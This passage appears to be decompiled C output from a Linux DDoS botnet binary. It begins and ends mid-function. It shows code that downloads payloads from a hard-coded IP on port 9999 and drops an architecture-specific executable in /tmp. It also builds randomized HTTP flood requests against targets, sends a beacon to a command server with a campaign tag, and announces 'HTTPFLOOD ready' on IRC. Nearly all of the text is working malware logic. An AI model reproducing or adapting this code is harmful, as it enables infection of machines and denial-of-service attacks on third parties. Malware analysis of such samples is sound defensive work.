LAB_00403efc:
      uVar2 = 1;
      goto LAB_00403f00;
    }
    local_3d0[0] = *(long *)PTR_DAT_0051ff18;
    local_3d0[1] = *(undefined8 *)PTR_DAT_0051fe20;
    local_3d0[2] = *(undefined8 *)PTR_DAT_0051fef0;
    local_3d0[3] = 0;
    for (; *plVar4 != 0; plVar4 = plVar4 + 1) {
      iVar1 = FUN_00402af0(*plVar4,auStack_268);
      if (iVar1 == 0) {
        FUN_004467a0(acStack_368,0x100,2,0x100,"http://%s:%d/%s","217.216.234.216",9999,param_1);
        local_3a0 = &DAT_004bad9b;
        local_398 = "10";
        puStack_3a8 = &DAT_004bad98;
        local_390 = "-O";
        local_378 = (char *)0x0;
        local_3b0 = auStack_268;
        local_388 = param_2;
        local_380 = acStack_368;
        iVar1 = FUN_00402814(&local_3b0);
        if ((iVar1 == 0) && (iVar1 = FUN_00403cb0(param_2), iVar1 != 0)) goto LAB_00403efc;
      }
    }
    local_3d0[0] = *(long *)PTR_DAT_0051ff90;
    local_3d0[1] = *(undefined8 *)PTR_DAT_0051fe70;
    local_3d0[2] = *(undefined8 *)PTR_DAT_0051fbf0;
    local_3d0[3] = 0;
    for (; *plVar3 != 0; plVar3 = plVar3 + 1) {
      iVar1 = FUN_00402af0(*plVar3,auStack_268);
      if (iVar1 == 0) {
        FUN_004467a0(acStack_368,0x100,2,0x100,"http://%s:%d/%s","217.216.234.216",9999,param_1);
        puStack_3a8 = &DAT_004bada1;
        local_3a0 = &DAT_004bada4;
        local_388 = (char *)0x0;
        local_3b0 = auStack_268;
        local_398 = param_2;
        local_390 = acStack_368;
        iVar1 = FUN_00402814(&local_3b0);
        if ((iVar1 == 0) && (iVar1 = FUN_00403cb0(param_2), iVar1 != 0)) goto LAB_00403efc;
      }
    }
    iVar1 = FUN_00402af0(*(undefined8 *)PTR_DAT_0051fd70,auStack_268);
    if (iVar1 == 0) {
      puStack_3a8 = &DAT_004bada7;
      local_3a0 = &DAT_004d71f0;
      local_398 = "-p";
      local_390 = "fuckoff";
      local_388 = "217.216.234.216";
      uStack_370 = 0;
      local_3b0 = auStack_268;
      local_380 = param_1;
      local_378 = param_2;
      iVar1 = FUN_00402814(&local_3b0);
      if ((iVar1 == 0) && (iVar1 = FUN_00403cb0(param_2), iVar1 != 0)) goto LAB_00403efc;
    }
  }
  uVar2 = 0xffffffff;
LAB_00403f00:
  if (local_68 - *(long *)PTR_DAT_0051fb38 != 0) {
    FUN_00446880(uVar2,PTR_DAT_0051fb38,0,local_68 - *(long *)PTR_DAT_0051fb38);
  }
  return;
}

// ---- FUN_0040402c @ 0040402c ----

undefined8 FUN_0040402c(long param_1,long param_2,undefined2 param_3,undefined4 param_4)

{
  int iVar1;
  char *pcVar2;
  undefined1 *local_1c0;
  char *pcStack_1b8;
  long local_1b0;
  undefined1 *puStack_1a8;
  undefined1 *local_1a0;
  undefined *puStack_198;
  undefined *local_190;
  char *local_188;
  undefined8 uStack_180;
  undefined1 auStack_178 [16];
  undefined1 auStack_168 [16];
  undefined8 local_158;
  undefined8 uStack_150;
  undefined8 uStack_148;
  undefined8 uStack_140;
  undefined8 local_138;
  undefined8 uStack_130;
  undefined8 uStack_128;
  undefined8 uStack_120;
  undefined1 auStack_118 [64];
  undefined1 auStack_d8 [128];
  long local_58;
  
  local_58 = *(long *)PTR_DAT_0051fb38;
  if (param_1 != 0 && param_2 != 0) {
    local_158 = 0;
    uStack_150 = 0;
    uStack_148 = 0;
    uStack_140 = 0;
    local_138 = 0;
    uStack_130 = 0;
    uStack_128 = 0;
    uStack_120 = 0;
    FUN_00403058(&local_158,0x40);
    iVar1 = FUN_0043c380(&local_158,&DAT_004bac6e);
    if (iVar1 == 0) {
      pcVar2 = "amd64";
    }
    else {
      iVar1 = FUN_0043c380(&local_158,&DAT_004bac32);
      if (iVar1 == 0) {
        pcVar2 = "386";
      }
      else {
        iVar1 = FUN_0043c380(&local_158,"aarch64");
        if (iVar1 == 0) {
          pcVar2 = "arm64";
        }
        else {
          iVar1 = FUN_0043c380(&local_158,"armv7");
          if (iVar1 == 0) {
            pcVar2 = "arm7";
          }
          else {
            pcVar2 = "arm";
            iVar1 = FUN_0043c380(&local_158,&DAT_004bac4f);
            if (iVar1 != 0) {
              pcVar2 = "mipsel";
              iVar1 = FUN_0043c380(&local_158,"mipsel");
              if (iVar1 != 0) {
                pcVar2 = "mips";
                iVar1 = FUN_0043c380(&local_158,&DAT_004bac64);
                if (iVar1 != 0) goto LAB_00404244;
              }
            }
          }
        }
      }
    }
    FUN_004467a0(auStack_118,0x40,2,0x40,"methods.%s",pcVar2);
    FUN_004467a0(auStack_d8,0x80,2,0x80,"/tmp/.m_%s",pcVar2);
    iVar1 = FUN_00443580(auStack_d8,1);
    if (iVar1 != 0) {
      iVar1 = FUN_00403d70(auStack_118,auStack_d8);
      if (iVar1 != 1) goto LAB_00404244;
      FUN_00443620(auStack_d8,0x1ed);
    }
    iVar1 = FUN_00403cb0(auStack_d8);
    if (iVar1 != 0) {
      FUN_004467a0(auStack_178,0x10,2,0x10,"%u",param_3);
      FUN_004467a0(auStack_168,0x10,2,0x10,"%u",param_4);
      iVar1 = FUN_0043c380(param_1,&DAT_004bab43);
      if (iVar1 == 0) {
        puStack_198 = &DAT_004bc234;
        pcStack_1b8 = "cf";
        local_190 = &DAT_004bac72;
        local_188 = "";
        uStack_180 = 0;
      }
      else {
        iVar1 = FUN_0043c380(param_1,"discord");
        if (iVar1 != 0) goto LAB_00404244;
        pcStack_1b8 = "discord";
        puStack_198 = (undefined *)0x0;
      }
      local_1c0 = auStack_d8;
      local_1b0 = param_2;
      puStack_1a8 = auStack_178;
      local_1a0 = auStack_168;
      FUN_00440f20(auStack_d8,&local_1c0);
    }
  }
LAB_00404244:
  if (local_58 - *(long *)PTR_DAT_0051fb38 != 0) {
    FUN_00446880(PTR_DAT_0051fb38,0,local_58 - *(long *)PTR_DAT_0051fb38);
  }
  return 0xffffffff;
}

// ---- FUN_004042dc @ 004042dc ----

ulong FUN_004042dc(uint param_1)

{
  undefined4 uVar1;
  int iVar2;
  ulong uVar3;
  ulong uVar4;
  int iVar5;
  undefined2 local_48;
  ushort local_46;
  undefined8 local_44;
  undefined4 local_3c;
  long local_38;
  
  iVar5 = 4;
  local_46 = (ushort)(param_1 >> 8) & 0xff | (ushort)((param_1 & 0xff00ff) << 8);
  local_38 = *(long *)PTR_DAT_0051fb38;
  local_48 = 2;
  local_44 = 0;
  local_3c = 0;
  uVar1 = FUN_00446bc0("127.0.0.1",2,0);
  local_44 = CONCAT44(local_44._4_4_,uVar1);
  do {
    uVar3 = FUN_00446400(2,2,0);
    uVar4 = uVar3 & 0xffffffff;
    if ((int)uVar3 < 0) {
      uVar4 = 0;
      goto LAB_00404384;
    }
    iVar2 = FUN_00446120(uVar3,&local_48,0x10);
    if (iVar2 == 0) goto LAB_00404384;
    FUN_00443680(uVar4);
    FUN_004025a0(param_1 & 0xffff);
    FUN_00445140(150000);
    iVar5 = iVar5 + -1;
  } while (iVar5 != 0);
  uVar4 = 0xffffffff;
LAB_00404384:
  if (local_38 - *(long *)PTR_DAT_0051fb38 != 0) {
    FUN_00446880(PTR_DAT_0051fb38,0,local_38 - *(long *)PTR_DAT_0051fb38);
  }
  return uVar4;
}

// ---- FUN_00404ae8 @ 00404ae8 ----

void FUN_00404ae8(long param_1,uint param_2,ulong param_3,undefined4 param_4)

{
  bool bVar1;
  int iVar2;
  bool bVar3;
  int iVar4;
  uint uVar5;
  undefined *puVar6;
  undefined *puVar7;
  undefined8 uVar8;
  long lVar9;
  undefined8 *puVar10;
  undefined1 auStack_d48 [64];
  undefined1 auStack_d08 [256];
  undefined1 auStack_c08 [512];
  undefined1 auStack_a08 [64];
  uint local_9c8;
  undefined4 local_9c4;
  int local_9c0;
  undefined4 local_9bc;
  uint local_9b8;
  long local_9b0;
  undefined8 local_9a8 [11];
  undefined8 local_950;
  undefined1 auStack_3a8 [64];
  undefined1 auStack_368 [256];
  undefined1 auStack_268 [512];
  long local_68;
  
  local_950 = 0;
  param_2 = param_2 & 0xffff;
  local_68 = *(long *)PTR_DAT_0051fb38;
  FUN_0041e300(0xd,1);
  thunk_FUN_00400290(auStack_368,0,0x100);
  thunk_FUN_00400290(auStack_268,0,0x200);
  iVar4 = FUN_0043c664(param_1,&DAT_004badf5,7);
  if (iVar4 == 0) {
    param_1 = param_1 + 7;
    bVar1 = true;
    bVar3 = false;
  }
  else {
    iVar4 = FUN_0043c664(param_1,"https://",8);
    bVar1 = iVar4 == 0;
    if (bVar1) {
      param_1 = param_1 + 8;
    }
    bVar3 = true;
  }
  puVar6 = (undefined *)FUN_0043c200(param_1,0x2f);
  puVar7 = (undefined *)FUN_0043c200(param_1,0x3a);
  if (puVar7 == (undefined *)0x0) {
    if (puVar6 != (undefined *)0x0) goto LAB_00404db8;
    FUN_00402ab0(auStack_368,param_1);
    if (param_2 == 0) {
      if (bVar1) {
        param_2 = 0x1bb;
        if (!bVar3) {
          param_2 = 0x50;
        }
      }
      else {
        param_2 = 0x50;
      }
    }
  }
  else {
    if (puVar6 != (undefined *)0x0 && puVar6 <= puVar7) {
LAB_00404db8:
      iVar4 = (int)puVar6 - (int)param_1;
      if (0xff < iVar4) {
        iVar4 = 0xff;
      }
      FUN_00446700(auStack_368,param_1,(long)iVar4,0x100);
      auStack_368[iVar4] = 0;
      if ((param_2 == 0) && (param_2 = 0x50, bVar3)) {
        param_2 = 0x1bb;
      }
      goto LAB_00404c08;
    }
    iVar4 = (int)puVar7 - (int)param_1;
    if (0xff < iVar4) {
      iVar4 = 0xff;
    }
    FUN_00446700(auStack_368,param_1,(long)iVar4,0x100);
    auStack_368[iVar4] = 0;
    uVar5 = FUN_0041e860(puVar7 + 1);
    if ((((int)uVar5 < 1) && (uVar5 = param_2, param_2 == 0)) && (uVar5 = 0x50, bVar3)) {
      uVar5 = 0x1bb;
    }
    param_2 = uVar5;
    if (puVar6 != (undefined *)0x0) goto LAB_00404c08;
  }
  puVar6 = &DAT_004badfb;
LAB_00404c08:
  FUN_00402ab0(auStack_268,puVar6);
  iVar4 = FUN_0040309c(auStack_368);
  if (iVar4 != 0) {
    uVar8 = FUN_00446900();
    FUN_00402ab0(auStack_3a8,uVar8);
    FUN_00402ab0(auStack_d08,auStack_368);
    FUN_00402ab0(auStack_c08,auStack_268);
    FUN_00402ab0(auStack_a08,auStack_3a8);
    local_9c8 = param_2;
    local_9c4 = param_4;
    local_9bc = FUN_00402974(auStack_268);
    lVar9 = FUN_0043c200(auStack_268,0x3f);
    local_9b8 = (uint)(lVar9 != 0);
    local_9b0 = FUN_004405a0(0);
    local_9b0 = local_9b0 + (param_3 & 0xffffffff);
    lVar9 = FUN_00442d80(0x54);
    if (0x40 < lVar9) {
      lVar9 = 0x40;
    }
    if (lVar9 < 1) {
      lVar9 = 1;
    }
    iVar4 = 0;
    iVar2 = (int)lVar9 * 4;
    if (0xc0 < iVar2) {
      iVar2 = 0xc0;
    }
    if (iVar2 < 0x10) {
      iVar2 = 0x10;
    }
    local_9c0 = (int)lVar9 * 0x18 + 0xc0;
    if (0x400 < local_9c0) {
      local_9c0 = 0x400;
    }
    FUN_00431400(auStack_d48);
    FUN_00431440(auStack_d48,0x30000);
    puVar10 = local_9a8;
    do {
      iVar4 = iVar4 + 1;
      FUN_00431ca0(puVar10,auStack_d48,FUN_00406d5c,auStack_d08);
      puVar10 = puVar10 + 1;
    } while (iVar4 != iVar2);
    lVar9 = 0;
    FUN_004313a0(auStack_d48);
    do {
      puVar10 = local_9a8 + lVar9;
      lVar9 = lVar9 + 1;
      FUN_00432c00(*puVar10,0);
    } while ((int)lVar9 < iVar2);
  }
  if (local_68 - *(long *)PTR_DAT_0051fb38 != 0) {
    FUN_00446880(PTR_DAT_0051fb38,0,local_68 - *(long *)PTR_DAT_0051fb38);
  }
  return;
}

// ---- FUN_00404e64 @ 00404e64 ----

undefined8 FUN_00404e64(long param_1)

{
  uint uVar1;
  uint uVar2;
  uint uVar3;
  undefined4 uVar4;
  int iVar5;
  uint uVar6;
  long lVar7;
  long lVar8;
  undefined8 uVar9;
  undefined8 uVar10;
  undefined8 uVar11;
  undefined8 uVar12;
  undefined8 uVar13;
  undefined8 uVar14;
  undefined8 uVar15;
  undefined8 uVar16;
  undefined8 extraout_x1;
  char *pcVar17;
  char *pcVar18;
  char *local_32e8;
  undefined4 local_32b4;
  long alStack_32b0 [9];
  char local_3268;
  char local_3267;
  undefined1 auStack_3068 [312];
  undefined8 local_2f30;
  undefined1 auStack_2068 [8192];
  long local_68;
  
  local_2f30 = 0;
  local_68 = *(long *)PTR_DAT_0051fb38;
  uVar16 = 0;
  do {
    lVar7 = FUN_004405a0(0,uVar16);
    if (*(long *)(param_1 + 0x348) <= lVar7) {
      if (local_68 - *(long *)PTR_DAT_0051fb38 != 0) {
        FUN_00446880(PTR_DAT_0051fb38,0,local_68 - *(long *)PTR_DAT_0051fb38);
      }
      return 0;
    }
    lVar7 = FUN_0040bdb0(param_1 + 0x300,param_1,*(undefined4 *)(param_1 + 0x340),4000,1);
    if (lVar7 == 0) {
      iVar5 = 1000;
    }
    else {
      uVar16 = FUN_0040e7e0();
      if (-1 < (int)uVar16) {
        local_32b4 = 1;
        FUN_004463a0(uVar16,6,1,&local_32b4,4);
      }
      uVar2 = FUN_004043c4();
      uVar6 = 0;
      local_32e8 = "%s?_=%u";
      do {
        lVar8 = FUN_004405a0(0);
        if (*(long *)(param_1 + 0x348) <= lVar8) break;
        uVar16 = FUN_004094f0();
        FUN_00402ab0(&local_3268,param_1 + 0x100);
        uVar3 = FUN_004043c4();
        if ((local_3268 == '/') && (local_3267 == '\0')) {
          thunk_FUN_00400290(alStack_32b0,&PTR_DAT_00520040,0x48);
          pcVar18 = (char *)alStack_32b0[uVar3 % 9];
          if (*pcVar18 != '\0') {
            pcVar17 = "%s?_=%u";
            goto LAB_00404fcc;
          }
          FUN_004467a0(auStack_3068,0x280,2,0x280,"/?_=%u",uVar3);
        }
        else {
          lVar8 = FUN_0043c200(&local_3268,0x3f);
          pcVar18 = &local_3268;
          pcVar17 = local_32e8;
          if (lVar8 != 0) {
            pcVar17 = "%s&_=%u";
          }
LAB_00404fcc:
          FUN_004467a0(auStack_3068,0x280,2,0x280,pcVar17,pcVar18,uVar3);
        }
        FUN_00402ab0(&local_3268,auStack_3068);
        uVar9 = FUN_004093bc();
        uVar10 = FUN_00409414();
        uVar11 = FUN_004093e8();
        uVar12 = FUN_00409440();
        uVar13 = FUN_00409498();
        uVar14 = FUN_0040946c();
        uVar15 = FUN_004094c4();
        uVar4 = FUN_004467a0(auStack_3068,0x1000,2,0x1000,
                             "%s %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\nAccept: %s\r\nAccept-Language: %s\r\nAccept-Encoding: %s\r\nCache-Control: %s\r\nConnection: keep-alive\r\nUpgrade-Insecure-Requests: 1\r\nSec-Fetch-Dest: document\r\nSec-Fetch-Mode: navigate\r\nSec-Fetch-Site: none\r\nSec-Fetch-User: ?1\r\nsec-ch-ua: %s\r\nX-Forwarded-For: %s\r\n\r\n"
                             ,uVar16,&local_3268,param_1,uVar9,uVar10,uVar11,uVar12,uVar13,uVar14,
                             uVar15);
        iVar5 = FUN_0040e6d0(lVar7,auStack_3068,uVar4);
        if (iVar5 < 1) break;
        FUN_0040e724(lVar7,auStack_2068,0x2000);
        if (uVar6 == 0) {
LAB_00405140:
          uVar3 = FUN_004043c4();
          iVar5 = uVar3 % 0x4e21 + 5000;
        }
        else {
          uVar3 = FUN_004043c4();
          uVar3 = (uVar3 & 3) + 3;
          uVar1 = 0;
          if (uVar3 != 0) {
            uVar1 = uVar6 / uVar3;
          }
          if (uVar6 != uVar1 * uVar3) goto LAB_00405140;
          uVar3 = FUN_004043c4();
          iVar5 = uVar3 % 0x11171 + 30000;
        }
        uVar6 = uVar6 + 1;
        FUN_00445140(iVar5);
      } while ((int)uVar6 < (int)(uVar2 % 6 + 3));
      FUN_0040e7f4(lVar7);
      uVar6 = FUN_004043c4();
      iVar5 = uVar6 % 0x2ee1 + 3000;
    }
    FUN_00445140(iVar5);
    uVar16 = extraout_x1;
  } while( true );
}

// ---- FUN_004054b4 @ 004054b4 ----

void FUN_004054b4(void)

{
  undefined *puVar1;
  int iVar2;
  undefined4 uVar3;
  ulong uVar4;
  long lVar5;
  undefined4 local_4c;
  undefined2 local_48;
  undefined8 local_46;
  undefined4 local_3e;
  undefined2 local_3a;
  undefined1 auStack_38 [4];
  uint local_34;
  long local_28;
  
  puVar1 = PTR_DAT_0051fb38;
  local_28 = *(long *)PTR_DAT_0051fb38;
  iVar2 = FUN_00446400(2,2,0);
  if (iVar2 < 0) {
    uVar4 = local_28 - *(long *)puVar1;
    lVar5 = 0;
    if (uVar4 == 0) {
      FUN_00446bc0("127.0.0.1",0);
      return;
    }
  }
  else {
    local_48 = 2;
    local_46 = 0;
    local_3e = 0;
    local_3a = 0;
    uVar3 = FUN_00446bc0("8.8.8.8");
    local_46 = CONCAT62(CONCAT24(local_46._6_2_,uVar3),0x3500);
    FUN_00446180(iVar2,&local_48,0x10);
    local_4c = 0x10;
    FUN_004461c0(iVar2,auStack_38,&local_4c);
    FUN_00443680(iVar2);
    uVar4 = (ulong)local_34;
    lVar5 = local_28 - *(long *)puVar1;
    if (lVar5 == 0) {
      return;
    }
  }
  FUN_00446880(uVar4,lVar5);
}

// ---- FUN_00405e40 @ 00405e40 ----

void FUN_00405e40(undefined8 param_1,undefined8 param_2)

{
  int iVar1;
  undefined4 uVar2;
  int iVar3;
  undefined1 auStack_438 [968];
  undefined8 local_70;
  long local_38;
  
  local_70 = 0;
  local_38 = *(long *)PTR_DAT_0051fb38;
  iVar1 = FUN_00405cec(param_1,0x1bb,0);
  if (iVar1 != -1) {
    uVar2 = FUN_004405a0(0);
    iVar3 = FUN_004467a0(auStack_438,0x400,2,0x400,
                         "POST /api/v1/beacon HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\nX-Bot-Id: %s\r\nX-Campaign: %s\r\nX-Arch: %s\r\nContent-Type: application/json\r\nContent-Length: 118\r\nConnection: close\r\n\r\n{\"id\":\"%s\",\"cmp\":\"%s\",\"stage\":\"beacon\",\"uptime\":%u,\"token\":\"eyJhbGciOiJIUzI1NiJ9.decoy.token\"}"
                         ,param_2,
                         "Mozilla/5.0 (Windows NT 6.1; WOW64) Chrome/54.0.2840.87 Safari/537.36",
                         &DAT_004d7406,"op-cascade-2024",&DAT_004bb0a0,&DAT_004d7406,
                         "op-cascade-2024",uVar2);
    if (0 < iVar3) {
      FUN_00446320(iVar1,auStack_438,(long)iVar3,0x4000);
    }
    FUN_00443680(iVar1);
  }
  if (local_38 - *(long *)PTR_DAT_0051fb38 != 0) {
    FUN_00446880(PTR_DAT_0051fb38,0,local_38 - *(long *)PTR_DAT_0051fb38);
  }
  return;
}

// ---- FUN_00405f30 @ 00405f30 ----

void FUN_00405f30(void)

{
  int iVar1;
  undefined1 auStack_228 [512];
  long local_28;
  
  local_28 = *(long *)PTR_DAT_0051fb38;
  iVar1 = FUN_00405cec("185.199.108.153",0x1a0b);
  if (iVar1 != -1) {
    FUN_004467a0(auStack_228,0x200,2,0x200,
                 "NICK bot-%s\r\nUSER %s 8 * :%s\r\nJOIN #%s\r\nPRIVMSG #%s :HTTPFLOOD ready\r\n",
                 &DAT_004d741e,&DAT_004d741e,&DAT_004d7406,"op-cascade-2024","op-cascade-2024");
    FUN_00446320(iVar1,auStack_228,0x96,0x4000);
    FUN_00443680(iVar1);
  }
  if (local_28 - *(long *)PTR_DAT_0051fb38 != 0) {
    FUN_00446880(PTR_DAT_0051fb38,0,local_28 - *(long *)PTR_DAT_0051fb38);
  }
  return;
}

// ---- FUN_00406194 @ 00406194 ----

void FUN_00406194(undefined8 param_1)

{
  bool bVar1;
  bool bVar2;
  bool bVar3;
  bool bVar4;
  uint uVar5;
  uint uVar6;
  undefined4 uVar7;
  undefined4 uVar8;
  int iVar9;
  uint uVar10;
  undefined4 uVar11;
  ulong uVar12;
  undefined8 uVar13;
  undefined *puVar14;
  char *pcVar15;
  char *pcVar16;
  long lVar17;
  undefined *puVar18;
  undefined4 local_1cc;
  undefined1 auStack_1c8 [160];
  undefined1 auStack_128 [192];
  long local_68;
  
  local_68 = *(long *)PTR_DAT_0051fb38;
  uVar5 = FUN_004043c4(PTR_DAT_0051fb38,0);
  uVar5 = uVar5 % 100;
  if (uVar5 < 0x32) {
    bVar1 = false;
    pcVar16 = "GET";
  }
  else if (uVar5 < 0x46) {
    bVar1 = true;
    pcVar16 = "POST";
  }
  else if (uVar5 < 0x50) {
    bVar1 = false;
    pcVar16 = "HEAD";
  }
  else if (uVar5 < 0x56) {
    bVar1 = false;
    pcVar16 = "OPTIONS";
  }
  else if (uVar5 < 0x5c) {
    bVar1 = true;
    pcVar16 = "PUT";
  }
  else if (uVar5 < 0x60) {
    pcVar16 = "PATCH";
    bVar1 = true;
  }
  else {
    bVar1 = false;
    pcVar16 = "DELETE";
  }
  uVar5 = FUN_004043c4();
  uVar5 = uVar5 % 10;
  pcVar15 = "HTTP/1.0";
  if (uVar5 != 0) {
    pcVar15 = "HTTP/1.1";
  }
  uVar6 = FUN_004043c4();
  puVar18 = (&PTR_s_google_com_00518ae8)[(int)(uVar6 % 0xc)];
  uVar6 = FUN_004043c4();
  if (uVar6 % 100 < 0x2d) {
    uVar6 = FUN_004043c4();
    puVar14 = (&PTR_DAT_00518860)[(int)(uVar6 % 0xe)];
LAB_00406290:
    FUN_0041fec0(auStack_1c8,0xa0,"%s",puVar14);
  }
  else {
    if (uVar6 % 100 < 0x46) {
      uVar12 = FUN_004043c4();
      puVar14 = (&PTR_s__wp_login_php_00518820)[uVar12 & 7];
      goto LAB_00406290;
    }
    uVar12 = FUN_004043c4();
    puVar14 = (&PTR_s__api_v1_users_005187e0)[uVar12 & 7];
    uVar12 = FUN_004043c4();
    uVar7 = 0x26;
    if ((uVar12 & 1) != 0) {
      uVar7 = 0x3f;
    }
    uVar8 = FUN_004043c4(0x3f);
    FUN_004467a0(auStack_1c8,0xa0,2,0xa0,"%s%cid=%u&ref=home",puVar14,uVar7,uVar8);
  }
  if (bVar1) {
    uVar12 = FUN_004043c4();
    if ((uVar12 & 1) == 0) {
      uVar6 = FUN_004043c4();
      uVar7 = FUN_004043c4();
      uVar10 = FUN_004043c4();
      bVar2 = false;
      iVar9 = FUN_004467a0(auStack_128,0xc0,2,0xc0,"email=u%u@m.example&pass=%08x&remember=%d",
                           uVar6 % 9999999,uVar7,uVar10 & 1);
    }
    else {
      uVar7 = FUN_004043c4();
      uVar8 = FUN_004043c4();
      uVar13 = FUN_004405a0(0);
      iVar9 = FUN_004467a0(auStack_128,0xc0,2,0xc0,"{\"user\":\"%u\",\"sid\":\"%08x\",\"ts\":%lu}",
                           uVar7,uVar8,uVar13);
      bVar2 = bVar1;
    }
    lVar17 = (long)iVar9;
  }
  else {
    bVar2 = false;
    lVar17 = 0;
  }
  local_1cc = 0;
  iVar9 = FUN_004060a0(param_1,0x800,&local_1cc,"%s %s %s\r\n",pcVar16,auStack_1c8,pcVar15);
  if ((iVar9 == 0) &&
     (iVar9 = FUN_004060a0(param_1,0x800,&local_1cc,"Host: %s\r\n",puVar18), iVar9 == 0)) {
    uVar6 = FUN_004043c4();
    iVar9 = FUN_004060a0(param_1,0x800,&local_1cc,"User-Agent: %s\r\n",
                         (&PTR_s_Mozilla_5_0__Windows_NT_10_0__Wi_00518a98)[(int)(uVar6 % 10)]);
    if (iVar9 == 0) {
      uVar6 = FUN_004043c4();
      uVar6 = uVar6 % 100;
      if (uVar6 < 0x2d) {
        pcVar16 = 
        "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8\r\n"
        ;
LAB_004064f8:
        iVar9 = FUN_004060a0(param_1,0x800,&local_1cc,pcVar16);
      }
      else {
        if (uVar6 < 0x3c) {
          pcVar16 = "Accept: application/json, text/plain, */*\r\n";
          goto LAB_004064f8;
        }
        if (0x4a < uVar6) {
          pcVar16 = 
          "Accept: image/avif,image/webp,image/png,image/svg+xml,image/*;q=0.8,*/*;q=0.5\r\n";
          goto LAB_004064f8;
        }
        uVar12 = FUN_004043c4();
        pcVar16 = "*/*";
        if ((uVar12 & 1) != 0) {
          pcVar16 = "text/css,*/*;q=0.1";
        }
        iVar9 = FUN_004060a0(param_1,0x800,&local_1cc,"Accept: %s\r\n",pcVar16);
      }
      if (iVar9 == 0) {
        uVar12 = FUN_004043c4();
        iVar9 = FUN_004060a0(param_1,0x800,&local_1cc,"Accept-Language: %s\r\n",
                             (&PTR_s_en_US_en_q_0_9_00518a58)[uVar12 & 7]);
        if (iVar9 == 0) {
          if (uVar5 == 0) {
            iVar9 = FUN_004043c4();
            pcVar16 = "gzip, deflate";
            bVar3 = 0x55555554 < (uint)(iVar9 * -0x55555555);
            bVar4 = iVar9 * -0x55555555 == 0x55555555;
          }
          else {
            iVar9 = FUN_004043c4();
            pcVar16 = "gzip, deflate, br";
            bVar3 = 0x11111110 < (uint)(iVar9 * -0x11111111);
            bVar4 = iVar9 * -0x11111111 == 0x11111111;
          }
          if (!bVar3 || bVar4) {
            pcVar16 = "identity";
          }
          iVar9 = FUN_004060a0(param_1,0x800,&local_1cc,"Accept-Encoding: %s\r\n",pcVar16);
          if (iVar9 == 0) {
            uVar10 = FUN_004043c4();
            uVar6 = 0x4b;
            if (uVar5 == 0) {
              uVar6 = 0x28;
            }
            pcVar16 = "close";
            if (uVar10 % 100 < uVar6) {
              pcVar16 = "keep-alive";
            }
            iVar9 = FUN_004060a0(param_1,0x800,&local_1cc,"Connection: %s\r\n",pcVar16);
            if (iVar9 == 0) {
              iVar9 = FUN_004043c4();
              if ((uint)(iVar9 * -0x55555555) < 0x55555556) {
                uVar5 = FUN_004043c4();
                iVar9 = FUN_004060a0(param_1,0x800,&local_1cc,"Cache-Control: max-age=%u\r\n",
                                     uVar5 % 0xe10);
                if (iVar9 != 0) goto LAB_00406328;
              }
              uVar12 = FUN_004043c4();
              if (((uVar12 & 1) != 0) ||
                 (iVar9 = FUN_004060a0(param_1,0x800,&local_1cc,"Upgrade-Insecure-Requests: 1\r\n"),
                 iVar9 == 0)) {
                uVar5 = FUN_004043c4();
                if ((uVar5 & 3) == 0) {
                  if (bVar1) {
                    pcVar16 = "empty";
                  }
                  else {
                    uVar12 = FUN_004043c4();
                    pcVar16 = "image";
                    if ((uVar12 & 1) != 0) {
                      pcVar16 = "document";
                    }
                  }
                  pcVar15 = "Sec-Fetch-Dest: %s\r\n";
LAB_00406740:
                  iVar9 = FUN_004060a0(param_1,0x800,&local_1cc,pcVar15,pcVar16);
                  if (iVar9 != 0) goto LAB_00406328;
                }
                else {
                  if ((uVar5 & 3) == 1) {
                    uVar12 = FUN_004043c4();
                    pcVar16 = "cors";
                    if ((uVar12 & 1) != 0) {
                      pcVar16 = "navigate";
                    }
                    pcVar15 = "Sec-Fetch-Mode: %s\r\n";
                    goto LAB_00406740;
                  }
                  if ((uVar5 & 3) == 2) {
                    uVar12 = FUN_004043c4();
                    pcVar16 = "cross-site";
                    if ((uVar12 & 1) != 0) {
                      pcVar16 = "same-origin";
                    }
                    pcVar15 = "Sec-Fetch-Site: %s\r\n";
                    goto LAB_00406740;
                  }
                }
                if (bVar1) {
                  uVar12 = FUN_004043c4();
                  if ((uVar12 & 1) == 0) {
                    iVar9 = FUN_004060a0(param_1,0x800,&local_1cc,"Origin: http://%s\r\n",puVar18);
LAB_0040688c:
                    if (iVar9 != 0) goto LAB_00406328;
                  }
                }
                else {
                  uVar12 = FUN_004043c4();
                  if ((uVar12 & 1) == 0) {
                    uVar12 = FUN_004043c4();
                    pcVar16 = "login";
                    if ((uVar12 & 1) != 0) {
                      pcVar16 = "index.html";
                    }
                    iVar9 = FUN_004060a0(param_1,0x800,&local_1cc,"Referer: http://%s/%s\r\n",
                                         puVar18,pcVar16);
                    goto LAB_0040688c;
                  }
                }
                iVar9 = FUN_004043c4();
                if ((uint)(iVar9 * -0x55555555) < 0x55555556) {
                  uVar7 = FUN_004043c4();
                  uVar8 = FUN_004043c4();
                  uVar11 = FUN_004043c4();
                  iVar9 = FUN_004060a0(param_1,0x800,&local_1cc,
                                       "Cookie: __gid=%08x; phpsessid=%08x; uid=%u\r\n",uVar7,uVar8,
                                       uVar11);
                  if (iVar9 != 0) goto LAB_00406328;
                }
                if (bVar1) {
                  pcVar16 = "application/x-www-form-urlencoded";
                  if (bVar2) {
                    pcVar16 = "application/json";
                  }
                  iVar9 = FUN_004060a0(param_1,0x800,&local_1cc,"Content-Type: %s\r\n",pcVar16);
                  if ((iVar9 != 0) ||
                     (iVar9 = FUN_004060a0(param_1,0x800,&local_1cc,"Content-Length: %zu\r\n",lVar17
                                          ), iVar9 != 0)) goto LAB_00406328;
                }
                iVar9 = FUN_004060a0(param_1,0x800,&local_1cc,"\r\n");
                if ((iVar9 == 0) &&
                   ((uVar7 = local_1cc, !(bool)(lVar17 != 0 & bVar1) ||
                    (iVar9 = FUN_004060a0(param_1,0x800,&local_1cc,"%s",auStack_128),
                    uVar7 = local_1cc, iVar9 == 0)))) goto LAB_0040632c;
              }
            }
          }
        }
      }
    }
  }
LAB_00406328:
  uVar7 = 0xffffffff;
LAB_0040632c:
  if (local_68 - *(long *)PTR_DAT_0051fb38 != 0) {
    FUN_00446880(uVar7,PTR_DAT_0051fb38,0,local_68 - *(long *)PTR_DAT_0051fb38);
  }
  return;
}

// ---- FUN_00408d80 @ 00408d80 ----

void FUN_00408d80(long param_1,uint param_2,ulong param_3)

{
  bool bVar1;
  bool bVar2;
  int iVar3;
